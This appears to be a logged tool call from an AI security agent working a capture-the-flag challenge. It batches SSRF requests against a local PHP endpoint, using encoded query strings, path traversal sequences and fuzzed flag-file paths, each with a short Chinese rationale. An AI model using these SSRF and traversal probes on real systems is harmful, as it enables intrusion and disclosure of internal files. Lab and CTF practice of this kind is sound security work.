# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"eq_validation","params":{"form":{"url":"http://127.0.0.1:4455/sku_validation%3Fsku%3DVAL456"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"%3F 编码将查询串嵌入 path，验证 query 是否被后端接收","tool_name":"do_http_request"},{"identifier":"eq_transfer","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer%3Fsku%3DTRF123"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"%3F 编码对 /sku_transfer 的对照","tool_name":"do_http_request"},{"identifier":"eq_process","params":{"form":{"url":"http://127.0.0.1:4455/sku_process%3Fdata%3DZmxhZw%3D%3D"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"%3F 编码向 sku_process 传递 data 参数","tool_name":"do_http_request"},{"identifier":"deep_traverse","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer/../../"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"多层路径穿越，观察是否回到根文档","tool_name":"do_http_request"},{"identifier":"enc_slash","params":{"form":{"url":"http://127.0.0.1:4455/sku_transfer%2F..%2F..%2Fflag"},"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php"},"reason":"编码斜杠 + 穿越组合探测","tool_name":"do_http_request"},{"identifier":"flag_variants","params":{"form":{"url":"{{params(u)}}"},"fuzztag":true,"max-requests":8,"method":"POST","timeout":20,"url":"http://127.0.0.1:8081/sku_url.php","variables":{"u":["http://127.0.0.1:4455/flag.txt","http://127.0.0.1:4455/flag.php","http://127.0.0.1:4455/flag.json","http://127.0.0.1:4455/SKU_FLAG","http://127.0.0.1:4455/sku_flag.txt","http://127.0.0.1:4455/sku_process/flag"]}},"reason":"针对 flag 的路径变体批量探测","tool_name":"do_http_request"}]}
```

